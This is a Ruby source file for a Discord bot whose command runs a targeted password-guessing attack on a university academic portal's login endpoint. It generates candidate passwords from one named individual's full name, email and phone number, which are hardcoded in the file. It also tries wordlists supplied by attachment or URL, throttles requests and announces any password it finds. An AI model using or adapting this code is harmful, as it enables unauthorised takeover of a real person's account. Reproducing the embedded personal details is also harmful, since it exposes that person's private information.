class Sunny

  # Generate personalized password candidates
  def self.personalized_passwords(name, email, phone)
    parts = name.split(" ").map(&:strip)
    local = email.split("@").first
    first = parts[0]
    last = parts[-1]
    second = parts[1]

    pass = []

    # Name variations
    pass << first.downcase
    pass << first.capitalize + last.downcase
    pass << first[0].downcase + last.downcase
    pass << first.downcase + last.downcase
    pass << local
    pass << first[0].downcase + second.downcase if second
    pass << parts.map { |p| p[0].downcase }.join

    # With numbers
    [2024, 2023, 2022, 123, 1234, 1990, 1985, 1995].each do |n|
      pass << first.downcase + n.to_s
      pass << first.capitalize + last.downcase + n.to_s
      pass << local + n.to_s
      pass << "isctem" + n.to_s
      pass << n.to_s + first.downcase
    end

    # With special chars
    pass << first.capitalize + last.downcase + "!"
    pass << local + "@123"
    pass << first[0].downcase + last.downcase + "#2024"
    pass << "isctem!" + first.downcase
    pass << first.capitalize + "!" + last.downcase

    # Phone-based
    pass << phone
    pass << phone[3..-1]
    pass << "849" + phone[3..5]
    pass << phone + "2024"
    pass << first.downcase + phone[-3..-1]
    pass << "isctem" + phone[-3..-1]

    # Common patterns
    pass += ["123456", "senha123", "isctem2024", "isctem!", "aluno123",
            "fcornelio2024", "fcornelio!", "Fausto!", "cornelio2024",
            "849073278", "84907", "fausto123", "cornelio!", "Isctem123"]

    pass.uniq
  end

  def self.try_password(username, password)
    uri = URI.parse("https://portalacademico.isctem.ac.mz/netpa/ajax")
    http = Net::HTTP.new(uri.host, uri.port)
    http.use_ssl = true

    params = {
      "_formsubmitstage" => "loginstage",
      "_formsubmitname" => "login",
      "ajax_mode" => "true",
      "_user" => username,
      "_pass" => password
    }

    request = Net::HTTP::Post.new(uri.path, {
      "Content-Type" => "application/x-www-form-urlencoded",
      "Referer" => "https://portalacademico.isctem.ac.mz/"
    })
    request.body = params.map { |k, v| "#{k}=#{URI.encode_www_form_component(v)}" }.join("&")

    response = http.request(request)
    body = response.body

    if body.include?("\"success\":true")
      return :success
    elsif body.include?("Palavra chave errada")
      return :wrong_password
    else
      return :user_not_found
    end
  end

  BOT.command :attempt do |event, *args|
    require 'net/http'
    require 'uri'

    TARGET_USER = "fcornelio"
    TARGET_NAME = "Fausto Martins Cornélio"
    TARGET_EMAIL = "fcornelio@isctem.ac.mz"
    TARGET_PHONE = "849073278"
    INTERVAL = 0.8

=begin
    # Phase 1: Personalized passwords
    event.channel.send("Phase 1: Testing personalized passwords for **#{TARGET_USER}**...")

    personalized = personalized_passwords(TARGET_NAME, TARGET_EMAIL, TARGET_PHONE)

    personalized.each_with_index do |pass, i|
      result = try_password(TARGET_USER, pass)
      if result == :success
        event.channel.send("🔓 **PASSWORD FOUND!** `#{pass}`")
        return
      end
      sleep(INTERVAL)
    end

    event.channel.send("Phase 1 complete. No luck.")
=end
    # Phase 2: Get passwords from attachment or URL
    passwords = []
    source = "unknown"

    if !event.message.attachments.empty? && event.message.attachments.first.filename =~ /\.txt$/
      attachment = event.message.attachments.first
      begin
        body = Sunny.fetch_url(attachment.url)
        passwords = body.split("\n").map(&:strip).reject(&:empty?)
        source = "attached file"
      rescue => e
        event.channel.send("Failed to download attachment: #{e.message}")
        return
      end
    elsif args.length > 0
      url = args.join(" ")
      if url =~ /^https?:\/\//
        begin
          body = Sunny.fetch_url(url)
          passwords = body.split("\n").map(&:strip).reject(&:empty?)
          source = "URL"
        rescue => e
          event.channel.send("Failed to download from URL: #{e.message}")
          return
        end
      else
        event.channel.send("No attachment found. Provide a .txt file or a URL starting with http(s)://")
        return
      end
    else
      event.channel.send("Provide either an attached .txt file or a password list URL.")
      return
    end

    event.channel.send("Phase 2: Testing #{passwords.size} passwords from #{source}...")

    passwords.each_with_index do |pass, i|
      next if pass.empty?

      result = try_password(TARGET_USER, pass)
      if result == :success
        event.channel.send("🔓 **PASSWORD FOUND!** `#{pass}` (line #{i + 1})")
        return
      end

      if (i + 1) % 100 == 0
        event.channel.send("Progress: #{i + 1}/#{passwords.size}")
      end

      sleep(INTERVAL)
    end

    event.channel.send("❌ Exhausted all attempts. Password not found.")
  end


end